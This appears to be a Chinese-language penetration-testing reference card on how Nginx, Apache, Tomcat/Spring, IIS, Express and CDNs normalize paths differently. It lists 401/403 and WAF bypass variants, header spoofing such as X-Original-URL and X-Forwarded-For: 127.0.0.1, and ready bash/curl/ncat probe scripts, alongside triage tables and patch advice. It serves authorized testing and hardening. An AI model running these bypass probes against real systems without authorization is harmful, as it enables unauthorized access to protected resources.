---
id: waf-and-401-403-normalization-matrix
title: "WAF 与 401/403 路径规范化矩阵：Nginx/Apache/Tomcat/Spring/IIS/Node/反代的解码层差异与绕过对照"
category: 01-Web
subcategory: waf-bypass
granularity: matrix
summary: "Nginx location/alias/merge_slashes、Apache AllowEncodedSlashes/MergeSlashes、Tomcat/Spring 矩阵参数与 ..;/、IIS 双重解码/ADS、Express/Node 路由与可信代理头、Cloudflare/反代之间的路径规范化、解码层数、HTTP 方法覆盖与 X-Original-URL/X-Rewrite-URL/X-Forwarded-* 语义差，附 curl --path-as-is 对照检测表。"
prerequisites:
  - "已获授权目标；只在目标自身的路径/鉴权边界上做低影响对照请求，不压测、不爆破"
  - "先确认前端反代、应用服务器、框架与 WAF 指纹（Server/X-Powered-By/错误页/重定向行为）"
  - "使用原始请求行（curl --path-as-is 或自建 socket）避免客户端先规范化路径"
reliability: medium
tags: [waf-bypass, 401-403, path-normalization, nginx, apache, tomcat, spring, iis, express, nodejs, cloudflare, reverse-proxy, x-original-url, x-rewrite-url, x-forwarded-for, method-override, path-as-is, encoded-slash, matrix-parameters]
sources:
  - "cloudflare-security-audit/skills/security-audit/WEB-PROTOCOL-AND-AUTH.md"
  - "cloudflare-security-audit/skills/security-audit/FRAMEWORK-DEFAULTS.md"
  - "cloudflare-security-audit/skills/security-audit/ATTACK-CLASSES.md"
  - "hack-skills/skills/401-403-bypass-techniques/SKILL.md"
  - "hack-skills/skills/waf-bypass-techniques/SKILL.md"
  - "hack-skills/skills/http-parameter-pollution/SKILL.md"
  - "hack-skills/skills/http-host-header-attacks/SKILL.md"
  - "PayloadsAllTheThings/Directory Traversal/README.md"
  - "PayloadsAllTheThings/Request Smuggling/README.md"
---

## 精确特征 / 触发判据（版本差异矩阵、结构体偏移表、常量魔数、识别特征或前提条件）

### 1. 各层路径规范化 / 解码行为差异矩阵

| 层 / 组件 | 解码与规范化行为（关键默认值） | 对 `..`、`;`、`//`、`%2e`、`%2f`、`%5c` 的处理 | 常见 401/403 绕过与触发面 | 失败/误报边界 |
|---|---|---|---|---|
| Nginx `location` | 先用规范化后的 URI（解码 `%XX`、合并 `//`、解析 `.`/`..`）匹配 location；`merge_slashes on`（默认）会合并重复斜杠；`location =` 精确 > `^~` 最长前缀 > 正则（按配置顺序）> 普通前缀 | `%2e%2e` 解码后参与规范化；`%2f` 默认不当作分隔符但会解码进 `$uri`；`$request_uri` 保留原始未解码形态，`$uri` 已规范化 | 前缀 location 用 `alias` 且未以 `/` 结尾时的 `..` 穿越；`location /static {}` 与 `location /static/ {}` 的匹配差；大小写敏感的 regex `~` 与 `~*` | 现代 Nginx 自身会折叠 `/../`；能否打到上游取决于 `proxy_pass` 是否带 URI（带 URI 时替换匹配前缀） |
| Nginx `alias` | `location /img { alias /data/images/; }` 与 `location /img/ { alias /data/images/; }` 语义不同；后者才与 location 尾部斜杠对齐 | 前缀 location 无尾斜杠 + alias 目录拼接可能形成越界读（错配时）；`try_files` 与 `root` 相对安全 | 请求 `/img../`、`/img..%2f`、`/img/%2e%2e/` 读上层目录；以 `alias` 指向的目录为界 | 不是所有 Nginx 版本都受影响；`disable_symlinks`/`open_file_cache` 不改变语义；看真实响应而不是猜版本 |
| Apache httpd | 请求 URI 先解码一次再映射文件系统；`AllowEncodedSlashes Off`（默认）对 `%2F` 直接 404；`MergeSlashes On` 自 2.4.39 起默认；`AcceptPathInfo` 控制额外路径段 | `%2e`、`%2f`：`%2F` 默认拒绝；`..` 在映射前规范化；`;` 不特殊；`\` 视平台 | `Location`/`Files` 与 `RewriteRule` 对已解码路径匹配；`RewriteCond %{THE_REQUEST}` 看原始请求；后缀处理（`AddHandler`/`SetHandler`）与大小写 | `mod_security` 规则可先拦截；`AllowEncodedSlashes NoDecode` 时 `%2F` 透传给后端但仍是路径字符；看 400/404/403 差异 |
| Tomcat / Servlet | 容器按 `/` 分段，剥离每段 `;jsessionid=...` 等矩阵参数后再映射 servlet；默认拒绝编码的 `/`（`%2f`）与 `\`（可配 `ALLOW_ENCODED_SLASH`/`ALLOW_BACKSLASH`） | `/admin;foo/` 映射到 `/admin`；`/admin/..;/` 在某些 Spring Security 版本被当作不同路径；`%2e` 解码一次 | Spring Security `StrictHttpFirewall` 未启用时 `;`、`//`、`..;/` 可让安全过滤链与 MVC 看到不同路径；后缀匹配 `/*.do`、`/admin.*` 例外放行 | Tomcat 9/10 默认拒绝 `%2f`；Spring Boot 默认防火墙拒绝 `;`、`//`、`\`；看容器错误码 400/404 |
| Spring MVC / Security | `AntPathRequestMatcher`/`PathPattern` 匹配解码后的 servletPath；矩阵参数默认被 `UrlPathHelper` 去除；`useSuffixPatternMatch` 在旧版本默认 true | `;` 参数、末尾 `/`、后缀 `.json`、`//`、`%2e`、编码斜杠都是经典差异点 | 安全规则写 `/admin/**` 而 MVC 把 `/admin;x/../user` 路由到别的 handler；`/admin.json` 命中 `*.json` 放行；`..;/` 绕过 | Spring Security 5.8+/6.x 默认 `StrictHttpFirewall` 更严格；先看 `/error` 返回与框架版本 |
| IIS | 默认一次 URL 解码后进入 ASP.NET；`%2e`→`.`；`\` 与 `/` 等价；NTFS 忽略尾随点/空格、8.3 短文件名、ADS `::$DATA` | `%252e` 双解码只在特定 handler 出现；`/admin%2f`、`/admin/..;/`、`/admin.`、`/admin::$DATA` 的差异 | `X-Original-URL` / `X-Rewrite-URL` 在启用 URL Rewrite 的站点可覆盖路径；`Web.config` 的 `<location path>` 与大小写/尾点差异；静态文件扩展名映射 | 多数 IIS 10 拒绝 `%2f`/`..`；ADS 需要 `NTFS` 且 IIS 未配置拒绝；错误页差异明显 |
| Express / Node (Koa) | `app.use('/admin', ...)` 默认按前缀匹配且大小写不敏感（`case sensitive routing` 默认关）；`strict routing` 默认关（`/x`≈`/x/`）；`path-to-regexp` 版本差异大 | 路由前 `decodeURIComponent` 一次，`%2f` 解码后成为分隔符；`req.path` 不含 query；`req.originalUrl` 保留原始形态 | 中间件按 `req.path.startsWith('/admin')` 判断被 `//admin`、`/admin/..;/`、大小写、`%2f` 绕过；反向代理传 `X-Forwarded-*` 时 `req.ip`/`trust proxy` 误判；`_method`/`X-HTTP-Method-Override` 覆盖方法 | Express 5 的 path-to-regexp 行为不同；`decodeURIComponent` 抛错会 400；先看 `X-Powered-By: Express` 与错误栈 |
| Cloudflare / 反代 / API 网关 | 边缘先规范化并可能合并斜杠/解码，WAF 规则匹配规范化前后两套视图；缓存键通常含 host+path（是否含 query 取决于配置） | `%2f`、`%2e`、双编码、大小写、分号在不同规则集上处理不同；`X-Forwarded-For`/`X-Real-IP` 可被客户端伪造，若源站信任会覆盖真实 IP | 源站与边缘对路径理解不一致导致 WAF 放行；`X-Original-URL` 若源站是 IIS/特定框架会被采信；`X-Forwarded-Host` 影响绝对 URL/重定向 | 只测自有域名；别把边缘 403 当源站防护；不同 CDN 默认不同，按响应头（`cf-ray`、`server`）确认 |

### 2. 可信代理头语义速查

| Header | 常见采信方 | 正常用途 | 危险条件 / 验证点 |
|---|---|---|---|
| `X-Original-URL` | IIS URL Rewrite、部分 .NET/Java 网关、旧版 Sitecore/Drupal 模块 | 反代改写后告知原始 URL | 若源站直接采信且未限制来源，可覆盖路由/鉴权路径；对比带/不带该头的 200/403 差异 |
| `X-Rewrite-URL` | IIS（`RewriteModule` 的 `HTTP_X_REWRITE_URL`）、部分 PHP 框架 | 重写后的 URL 还原 | 与 `X-Original-URL` 同理；只对确认启用的目标使用 |
| `X-Forwarded-For` / `X-Real-IP` | Express（`trust proxy`）、Django（`USE_X_FORWARDED_HOST`/`SECURE_PROXY_SSL_HEADER` 另配）、Spring `ForwardedHeaderFilter` | 记录客户端真实 IP、限流、后台白名单 | 源站直接信任客户端值可实现 127.0.0.1 白名单绕过、限流绕过、日志污染；看响应是否随头变化 |
| `X-Forwarded-Host` / `Forwarded: host=` | Django `ALLOWED_HOSTS`、Rails `trusted_proxies`、绝对 URL 生成 | 生成回调/重置链接 | Host 头注入、密码重置链接投毒；需控制 Host 且观察邮件/响应 Location |
| `X-Forwarded-Proto` | 框架判断 HTTPS、Secure Cookie、重定向 | TLS 终止在反代 | 伪造 `https` 影响 cookie 标志/redirect；结合 `trust proxy` 配置验证 |
| `X-HTTP-Method-Override` / `_method` | Laravel（POST `_method`）、Rails、Express `method-override`、Spring `HiddenHttpMethodFilter` | 表单模拟 PUT/DELETE/PATCH | 若鉴权只覆盖 GET/POST 或路由方法级规则不严，可把 POST 变成 DELETE/PUT；看 Allow 头与后端状态 |
| `X-Middleware-Subrequest` | Next.js（CVE-2025-29927 相关） | middleware 内部子请求标识 | 旧版 middleware 会信任该头跳过执行；需先证明基线被 middleware 拦截 |

### 3. `curl --path-as-is` 对照检测表（客户端默认会规范化）

| 测试目的 | 默认 curl（会折叠 `..`） | 必须加 `--path-as-is` 才能发出的原始路径 |
|---|---|---|
| 直连受保护路径 | `curl -i "$T/admin"` | `curl --path-as-is -i "$T/admin"` |
| 路径穿越 | `curl -i "$T/static/../admin"`（客户端折叠成 `/admin`，测不到） | `curl --path-as-is -i "$T/static/../admin"` |
| 编码点段 | 被保持但服务端可能解码 | `curl --path-as-is -i "$T/admin/%2e%2e/secret"` |
| 矩阵参数 | 被保持 | `curl --path-as-is -i "$T/admin;foo=bar/"` |
| 双斜杠 | 被保持 | `curl --path-as-is -i "$T//admin"` |
| 编码斜杠 | 被保持 | `curl --path-as-is -i "$T/admin%2f..%2fuser"` |
| 原始 HTTP/1.1 请求行 | 不适用 | `printf 'GET /admin/..;/ HTTP/1.1\r\nHost: T\r\nConnection: close\r\n\r\n' \| ncat --ssl T 443` |

## 核心原理与关键约束（只写决定成败的硬约束与绕过条件）

- **规范化顺序决定一切**：典型链路是 客户端 → CDN/WAF → 反代（Nginx/Apache）→ 应用服务器（Tomcat/IIS/Node）→ 框架路由。每一层可能各自解码一次、合并一次斜杠、截断一次 `;`。只有在"前一层放行、后一层按不同语义路由到受保护资源"时才形成绕过；单纯在某一层返回 403 不代表漏洞。
- **Nginx 的三条硬规则**：① `location` 匹配用的是规范化后的 URI，`$request_uri` 才是原始串；② `proxy_pass` 带 URI 时会用替换后的路径，不带 URI 时原样透传 `$request_uri`（需看配置，不可盲猜）；③ `alias` 必须与 `location` 的尾斜杠对齐，否则存在 `..` 拼接错位。测试时优先找 `/static` 这类前缀 location。
- **Apache 的两个开关**：`AllowEncodedSlashes Off`（默认）会对 `%2F` 返回 404；`MergeSlashes On`（2.4.39+ 默认）会合并 `//`。`RewriteRule` 匹配的是解码并规范化后的 URL，要看原始请求需用 `%{THE_REQUEST}`。若只看到 404，先区分是"路径不存在"还是"encoded slash 被拒"。
- **Tomcat/Spring 的矩阵参数**：Servlet 规范允许 `;name=value` 作为路径参数并从 requestURI 分段中剥离，因此 `/admin;x/../secret` 在容器层可能映射为 `/admin/../secret` 再规范化，而 Spring Security 的匹配器在旧版本看的是带 `;` 的 servletPath。Spring Security 5.8+/6.x 的 `StrictHttpFirewall` 默认拒绝 `;`、`//`、`\`、`%2f` 等，所以先看框架大版本与防火墙日志/400 响应。
- **IIS 的尾点/ADS/短名**：NTFS 对尾随 `.`、空格不敏感，`::$DATA` 指向默认数据流，8.3 短名可能暴露长文件名；但这些只在 IIS 未显式拒绝且站点使用静态文件处理时成立。`X-Original-URL`/`X-Rewrite-URL` 仅在安装 URL Rewrite 并启用对应 server variable 时生效，不要默认所有 IIS 都吃。
- **Node/Express 的方法覆盖**：`_method` 只在启用 `method-override` 时生效；`X-HTTP-Method-Override` 取决于中间件顺序（在鉴权前还是后）。`trust proxy` 未开时 `req.ip` 是直连地址；开启后 `X-Forwarded-For` 最左/最右取值由 `trust proxy` 数值/函数决定。路径绕过要看 `app.use` 前缀匹配（`/admin` 也会匹配 `/administrator`）。
- **WAF 绕过不是"万能编码"**：常见有效面包括参数污染（HPP 同名参数前后端取值不同）、Content-Type 切换（JSON→表单）、分块/大小写/注释符、Unicode 全角/overlong、URL 双重编码；但现代 WAF 会做归一化与多次解码，且云 WAF 的规则与源站行为可能不同。先做"同一请求在 WAF 前/后"的差异对照，再决定是否值得继续。
- **三态边界**：只有"带变体的请求返回了受保护内容/绕过了鉴权（且不带变体时 401/403）"才能写 `confirmed`；只有 200 但内容是登录页/WAF 挑战页/空壳则应归 `ruled_out`；只看到版本或只命中一个路径变体写 `open_proof_gap`。

## 可直接改参的检测 / 复核命令与结构片段（可立即复用的无害检测命令、请求骨架或分析片段）

### R1. 基线对照：正常路径 vs 规范化变体（只读，GET）

```bash
TARGET="https://target.example.com"
BASE=$(curl -sS -m 8 -o /dev/null -w '%{http_code} %{size_download}' "$TARGET/admin")
echo "baseline /admin -> $BASE"
for p in "/admin/" "//admin" "/./admin" "/%61dmin" "/admin%2f" "/admin;foo" "/admin;foo/../admin" "/admin/..;/admin" "/admin%2e" "/ADMIN" "/admin.json" "/admin..;/user" "/admin/./" "/static/../admin"; do
  R=$(curl --path-as-is -sS -m 8 -o /tmp/probe.$$ -w '%{http_code} %{size_download} %{content_type}' "$TARGET$p" 2>/dev/null || echo "ERR")
  HIT=$(grep -qiE 'admin|dashboard|token|user' /tmp/probe.$$ && echo BODY_HIT || echo -)
  printf '%-28s %-28s %s\n' "$p" "$R" "$HIT"
  rm -f /tmp/probe.$$
done
```

### R2. 原始请求行 / 代理头 / 方法覆盖探针

```bash
TARGET="https://target.example.com"
# 1) 原始请求行（绕过 curl 规范化；HTTP/1.1 需自行处理 TLS）
printf 'GET /admin/..;/ HTTP/1.1\r\nHost: target.example.com\r\nConnection: close\r\n\r\n' | ncat --ssl target.example.com 443 | sed -n '1,20p'
# 2) IIS/网关路径覆盖头：观察状态/长度/内容是否与基线不同
for h in 'X-Original-URL: /admin' 'X-Rewrite-URL: /admin' 'X-Forwarded-For: 127.0.0.1' 'X-Real-IP: 127.0.0.1'; do
  printf '%-32s ' "$h"
  curl -sS -m 8 -o /dev/null -w '%{http_code} %{size_download}\n' "$TARGET/" -H "$h"
done
# 3) 方法覆盖：POST 变 DELETE/PUT/PATCH 时是否绕过方法级鉴权
curl -sS -m 8 -X POST "$TARGET/api/item/1" -H 'X-HTTP-Method-Override: DELETE' -H 'Content-Type: application/x-www-form-urlencoded' --data '_method=DELETE' -o /dev/null -w 'override=%{http_code}\n'
# 4) HPP：同名参数两种取值，对比登录/查询响应差异（不爆破）
curl -sS -m 8 "$TARGET/api/search?role=user&role=admin" | head -c 300
```

### R3. 分层指纹与判定表

| 观察 | 判读 |
|---|---|
| `Server: nginx` + 403 页面为 Nginx 默认页 | 拦截发生在 Nginx 层；检查 `location` 优先匹配与 `alias`，变体需打到同一 server 块 |
| `Server: Apache` + `%2f` 返回 404、普通 `..` 返回 400 | `AllowEncodedSlashes Off`；优先试 `;`/大小写/尾点而非编码斜杠 |
| Tomcat 400 + `Invalid character found in the request target` | 容器拒绝该字符；不要再发同一变体，改为 `;`（若未启用防火墙）或换路径前缀 |
| 带 `X-Original-URL` 返回与基线不同的状态码/长度 | 源站可能采信覆盖头；再对比无该头与改 Host 的对照，确认不是 CDN 缓存 |
| 带 `X-Forwarded-For: 127.0.0.1` 后限流/白名单行为改变 | 信任链缺陷；记录响应差异与接口，不外扩扫描 |
| 变体返回 200 但 body 与登录页/WAF 挑战页一致 | 归 `ruled_out`（误报），不要写绕过成功 |

### R4. 常见误报与三态判定表

| 观察到的现象 | 可能根因 | 处置 |
|---|---|---|
| 所有变体都返回同一 200 页面 | 反代/SPA 兜底到 index.html，或 WAF 挑战页 | 对比响应哈希与基线；不是绕过 |
| `/%2e%2e/` 返回 400 而 `..` 返回 404 | 服务器先拒绝编码点段 | 记录为 `ruled_out`；尝试 `;`、大小写、尾点等该栈支持的轴 |
| `X-Forwarded-For: 127.0.0.1` 后仍被限流 | 源站未开启 trust proxy 或按连接 IP 统计 | 不是信任链缺陷；换 `X-Real-IP`/`Forwarded` 也需配置证据 |
| 带 `X-Original-URL` 返回 200 但内容为公开首页 | 头被忽略或只影响公开路由 | 必须用受保护资源/管理接口做对照 |
| `curl` 默认请求“绕过成功”，加 `--path-as-is` 后 404 | 客户端先折叠了 `..`，根本没发出穿越路径 | 所有路径测试固定使用 `--path-as-is` 或原始套接字 |
| 只命中一条路径却改写了 Host/方法/头 | 多个变量同时变化，无法归因 | 一次只改一个轴；保留基线请求与响应 |

- **判定口径**：`confirmed` 需要“无变体基线为 401/403、带指定变体返回真实受保护内容或成功状态变更”，且排除 CDN 缓存与 WAF 挑战页；`ruled_out` 是变体与基线一致、被统一拦截或只返回登录/挑战页；只看到版本/指纹/单次异常状态码但无法重复的，写 `open_proof_gap`。
- **补丁与回归建议**：统一各层规范化（Nginx `merge_slashes` 与 `location` 尾部斜杠、Apache `AllowEncodedSlashes`、Spring `StrictHttpFirewall`、Node 显式 `decodeURIComponent` 后路径段校验），鉴权在最终路由而非中间件前缀上做，所有代理头只在可信代理剥离后采信。
